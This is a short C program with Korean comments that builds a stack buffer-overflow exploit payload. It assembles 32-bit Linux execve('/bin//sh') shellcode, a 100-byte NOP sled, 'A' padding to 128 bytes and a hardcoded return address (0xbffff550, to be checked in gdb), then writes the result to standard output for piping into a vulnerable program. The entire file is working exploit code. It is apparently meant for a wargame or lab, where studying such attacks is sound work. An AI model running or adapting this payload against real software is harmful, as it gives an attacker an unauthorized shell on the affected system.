#include <unistd.h>
#include <string.h>

int main() {
    unsigned char shellcode[] =
        "\x31\xc0"              // xor    eax,eax
        "\x50"                  // push   eax
        "\x68\x2f\x2f\x73\x68"  // push   "//sh"
        "\x68\x2f\x62\x69\x6e"  // push   "/bin"
        "\x89\xe3"              // mov    ebx,esp
        "\x50"                  // push   eax
        "\x53"                  // push   ebx
        "\x89\xe1"              // mov    ecx,esp
        "\xb0\x0b"              // mov    al,0xb
        "\xcd\x80";             // int    0x80

    char payload[512];
    int offset = 100; // NOP sled 길이

    // NOP sled
    memset(payload, 0x90, offset);

    // shellcode 붙이기
    memcpy(payload + offset, shellcode, sizeof(shellcode) - 1);

    // 전체 길이 = NOP + shellcode + padding + return address
    int total = offset + sizeof(shellcode) - 1;

    // 패딩 (버퍼 크기까지 채우기)
    while (total < 128) payload[total++] = 'A';

    // 리턴 주소 삽입 (예: 스택 어디쯤 NOP sled 위치 — 주소는 gdb로 확인)
    // 예시: 0xbffff550
    unsigned int ret = 0xbffff550;
    memcpy(payload + total, &ret, 4);
    total += 4;

    // 출력: write는 null byte 포함 전체 출력
    write(1, payload, total);

    return 0;
}
